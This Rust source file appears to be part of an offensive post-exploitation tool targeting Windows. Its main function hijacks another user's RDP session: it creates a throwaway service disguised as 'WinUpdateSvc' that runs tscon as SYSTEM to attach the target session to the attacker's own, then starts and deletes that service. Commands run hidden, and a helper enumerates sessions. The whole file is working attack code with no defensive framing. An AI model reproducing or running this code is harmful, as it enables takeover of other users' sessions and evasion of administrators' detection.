use crate::utils::win32;

// Missing from windows-sys 0.52
#[link(name = "kernel32")]
extern "system" {
    fn ProcessIdToSessionId(dwProcessId: u32, pSessionId: *mut u32) -> i32;
}

#[allow(dead_code)]
pub fn list_sessions() -> String {
    win32::run_hidden("query", &["session"])
        .unwrap_or_else(|| "Failed to query sessions".into())
}

pub fn hijack_rdp_session(target_session_id: u32) -> bool {
    if !win32::is_elevated() {
        return false;
    }
    let our_session = get_current_session_id();
    let svc = "WinUpdateSvc";
    let cmd = format!(
        "cmd.exe /c tscon {} /dest:{}",
        target_session_id, our_session
    );

    let _ = win32::run_hidden(
        "sc",
        &[
            "create",
            svc,
            &format!("binpath= {}", cmd),
            "type=",
            "own",
            "start=",
            "demand",
        ],
    );
    let result = win32::run_hidden("sc", &["start", svc]);
    std::thread::sleep(std::time::Duration::from_secs(2));
    let _ = win32::run_hidden("sc", &["delete", svc]);
    result.is_some()
}

fn get_current_session_id() -> u32 {
    unsafe {
        let mut sid = 0u32;
        ProcessIdToSessionId(std::process::id(), &mut sid);
        sid
    }
}
